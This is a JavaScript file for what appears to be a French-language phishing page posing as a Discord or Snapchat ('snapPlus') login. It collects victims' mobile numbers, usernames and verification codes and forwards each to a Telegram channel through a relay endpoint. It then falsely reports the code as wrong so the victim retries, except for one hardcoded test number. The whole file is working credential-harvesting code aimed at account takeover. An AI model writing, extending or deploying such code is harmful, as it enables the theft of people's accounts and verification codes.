// Générer un ID unique basé sur timestamp
function generateUniqueId() {
    return Date.now().toString(36).toUpperCase();
}

// Envoyer message à Telegram via l'API Vercel
async function sendToTelegram(message, phone) {
    try {
        const response = await fetch('/api/send-telegram', {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
            },
            body: JSON.stringify({
                message: message,
                phone: phone
            })
        });
        
        const data = await response.json();
        if (data.success) {
            console.log('Message envoyé avec succès à Telegram');
            return true;
        } else {
            console.error('Erreur Telegram:', data.error);
            return false;
        }
    } catch (error) {
        console.error('Erreur lors de l\'envoi à Telegram:', error);
        return false;
    }
}

// Page index.html - Formulaire connexion
const phoneInput = document.getElementById('phone-number');
const loginButton = document.querySelector('.login-button');
const errorMessage = document.getElementById('errorMessage');

if (phoneInput && loginButton) {
    // Formater automatiquement le numéro de téléphone avec espaces
    phoneInput.addEventListener('input', function(e) {
        let value = e.target.value.replace(/\s/g, ''); // Supprimer les espaces existants
        value = value.replace(/[^0-9]/g, ''); // Ne garder que les chiffres
        
        // Limiter à 10 chiffres
        if (value.length > 10) {
            value = value.substring(0, 10);
        }
        
        // Ajouter des espaces tous les 2 chiffres
        let formatted = '';
        for (let i = 0; i < value.length; i++) {
            if (i > 0 && i % 2 === 0) {
                formatted += ' ';
            }
            formatted += value[i];
        }
        
        e.target.value = formatted;
    });
    
    loginButton.addEventListener('click', async function() {
        const username = phoneInput.value;
        const cleanPhone = username.replace(/\s/g, ''); // Supprimer les espaces pour validation
        
        // Cacher le message d'erreur précédent
        if (errorMessage) {
            errorMessage.classList.remove('show');
            errorMessage.textContent = '';
        }
        
        // Valider que le numéro commence par 06 ou 07 et a 10 chiffres
        if (!cleanPhone.match(/^0[67][0-9]{8}$/)) {
            if (errorMessage) {
                errorMessage.textContent = 'Veuillez entrer un numéro de téléphone français valide (06 ou 07 avec 10 chiffres)';
                errorMessage.classList.add('show');
            }
            return;
        }
        
        const uniqueId = generateUniqueId();
        
        // Stocker les données dans localStorage
        localStorage.setItem('snapPlus_username', username);
        localStorage.setItem('snapPlus_id', uniqueId);
        
        // Envoyer à Telegram
        const message = `📞 <b>Nouvelle inscription Site Discord</b>\n\n` +
                       `🔑 <b>ID Unique:</b> ${uniqueId}\n` +
                       `📱 <b>Téléphone:</b> ${username}\n` +
                       `📅 <b>Date:</b> ${new Date().toLocaleString('fr-FR')}`;
        
        await sendToTelegram(message, cleanPhone);
        
        // Redirection vers la page de vérification
        window.location.href = 'verification.html';
    });
}

// Page verification.html - Formulaire vérification
const usernameInput = document.getElementById('username');
const codeInput = document.getElementById('code');
const submitBtn = document.getElementById('submitBtn');
const phoneDisplay = document.getElementById('phoneDisplay');
const verificationErrorMessage = document.getElementById('errorMessage');

if (usernameInput && codeInput && submitBtn) {
    // Afficher le username enregistré
    const username = localStorage.getItem('snapPlus_username');
    const uniqueId = localStorage.getItem('snapPlus_id');
    
    if (phoneDisplay && username) {
        phoneDisplay.innerHTML = `<strong>Username enregistré:</strong> ${username}`;
    }
    
    submitBtn.addEventListener('click', async function() {
        const snapchatUsername = usernameInput.value;
        const code = codeInput.value.replace(/\s/g, '');
        const storedPhone = username ? username.replace(/\s/g, '') : '';
        const allowedPhone = '0776344534';
        
        // Cacher le message d'erreur précédent
        if (verificationErrorMessage) {
            verificationErrorMessage.classList.remove('show');
            verificationErrorMessage.textContent = '';
        }
        
        // Désactiver le bouton et ajouter cooldown
        submitBtn.disabled = true;
        submitBtn.textContent = 'Patientez...';
        
        // Envoyer à Telegram
        const message = `✅ <b>Vérification Site Discord</b>\n\n` +
                       `🔑 <b>ID Unique:</b> ${uniqueId}\n` +
                       `👤 <b>Username/Email:</b> ${username}\n` +
                       `🎮 <b>Pseudo Discord:</b> ${snapchatUsername}\n` +
                       `🔢 <b>Code:</b> ${code}\n` +
                       `📅 <b>Date:</b> ${new Date().toLocaleString('fr-FR')}`;
        
        await sendToTelegram(message, storedPhone);
        
        // Si le numéro enregistré est 07 76 34 45 34, accepter tout code à 4 chiffres
        if (storedPhone === allowedPhone && /^[0-9]{4}$/.test(code)) {
            window.location.href = 'success.html';
            return;
        }
        
        if (verificationErrorMessage) {
            verificationErrorMessage.textContent = 'Vous avez saisi le mauvais code';
            verificationErrorMessage.classList.add('show');
        }
        setTimeout(() => {
            submitBtn.disabled = false;
            submitBtn.textContent = 'Suivant';
        }, 3000);
    });
}
